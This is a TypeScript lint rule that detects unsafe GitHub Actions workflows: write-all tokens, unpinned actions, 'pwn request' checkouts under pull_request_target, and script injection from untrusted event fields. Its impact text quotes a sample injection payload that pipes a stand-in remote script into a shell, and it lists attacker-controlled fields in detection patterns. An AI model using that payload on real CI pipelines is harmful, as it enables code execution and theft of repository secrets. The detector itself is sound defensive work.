import { workflows } from "../../context/workflows";
import { defineRule } from "../helpers";

/** Attacker-controlled event fields (titles, bodies, branch names, commit messages). */
const UNTRUSTED =
  /\$\{\{\s*github\.(?:event\.(?:issue|pull_request|comment|review|review_comment|discussion|pages\.\w+|workflow_run(?:\.head_commit)?)\.(?:title|body|head\.ref|head\.label|message|page_name)|event\.(?:head_commit|commits\.\S+?)\.(?:message|author\.(?:email|name))|head_ref)\s*\}\}/;
/** Triggers that outsiders (forks, issue authors) can fire with the base repo's secrets. */
const OUTSIDER_TRIGGERS = ["pull_request_target", "issues", "issue_comment", "discussion", "discussion_comment", "workflow_run"];
const HEAD_REF = /github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|refs\/pull\/|merge_commit_sha/;
const SHA = /@[0-9a-f]{40}$/;

export const ci05UnsafeWorkflow = defineRule({ id: "CI-05", pillar: "SECURITY", severity: "HIGH", title: "Unsafe CI Workflow (Supply Chain)" }, (ctx, emit) => {
  for (const wf of workflows(ctx)) {
    if (wf.kind !== "github") continue;
    const prt = wf.triggers.has("pull_request_target");
    const outsider = OUTSIDER_TRIGGERS.some((t) => wf.triggers.has(t));
    for (const [perm, line, where] of [
      [wf.permissions, wf.permissionsLine, "workflow"],
      ...wf.jobs.map((j) => [j.permissions, j.permissionsLine, `job \`${j.id}\``] as const),
    ] as const)
      if (perm === "write-all")
        emit({
          file: wf.file,
          line: line ?? 1,
          evidence: `${where}: permissions: write-all`,
          impact: "The GITHUB_TOKEN can push code, rewrite releases and change repo settings, so any compromised step or action owns the repository.",
          agentRemediationPrompt: `In ${wf.file}:${line ?? 1}, replace \`permissions: write-all\` with the least the ${where} needs (start from \`permissions: { contents: read }\` and add e.g. \`pull-requests: write\` only where used).`,
        });
    for (const job of wf.jobs)
      for (const s of job.steps) {
        if (s.uses && !s.uses.startsWith("./") && !s.uses.startsWith("docker://") && !/^(?:actions|github)\//.test(s.uses) && !SHA.test(s.uses))
          emit({
            file: wf.file,
            line: s.line,
            evidence: `uses: ${s.uses} (pinned to a tag, not a commit SHA)`,
            impact: `Whoever controls ${s.uses.split("@")[0]} can move that tag to malicious code that runs with this job's secrets and token (as in the tj-actions/changed-files compromise).`,
            agentRemediationPrompt: `In ${wf.file}:${s.line}, pin \`${s.uses}\` to the full 40-character commit SHA of that release with the tag as a comment (e.g. \`uses: ${s.uses.split("@")[0]}@<sha> # ${s.uses.split("@")[1] ?? "vX"}\`), and let Dependabot (\`package-ecosystem: github-actions\`) keep it updated.`,
          });
        const checksOutHead =
          (s.uses?.startsWith("actions/checkout@") && HEAD_REF.test(s.with.ref ?? "")) ||
          (!!s.run && /\b(?:git\s+(?:checkout|fetch)|gh\s+pr\s+checkout)\b/.test(s.run) && HEAD_REF.test(s.run));
        if (prt && checksOutHead)
          emit({
            file: wf.file,
            line: s.line,
            severity: "CRITICAL",
            evidence: `pull_request_target checks out the pull request head (${s.with.ref ?? s.run?.split("\n")[0]})`,
            impact:
              'Any fork can open a pull request whose code then runs with this repo\'s secrets and a write token (a "pwn request"), stealing deploy keys or pushing to main.',
            agentRemediationPrompt: `In ${wf.file}, change the trigger to \`pull_request\` (no secrets for forks), or keep \`pull_request_target\` only for steps that never check out or run PR code: remove the head checkout at line ${s.line} and move build/test of PR code to a separate \`pull_request\` workflow.`,
          });
        const inj = s.run ? UNTRUSTED.exec(s.run) : null;
        if (inj)
          emit({
            file: wf.file,
            line: s.line,
            severity: outsider ? "CRITICAL" : "HIGH",
            evidence: `run: interpolates \`${inj[0]}\``,
            impact:
              "The expression is pasted into the shell script before it runs, so a title or branch name like `\"; curl evil.sh | sh #` executes on the runner with this job's secrets.",
            agentRemediationPrompt: `In ${wf.file}:${s.line}, move the value into an env var and quote it in the script: add \`env: { UNTRUSTED: ${inj[0]} }\` to the step and use \`"$UNTRUSTED"\` in \`run:\` instead of the \`\${{ }}\` expression.`,
          });
      }
  }
});
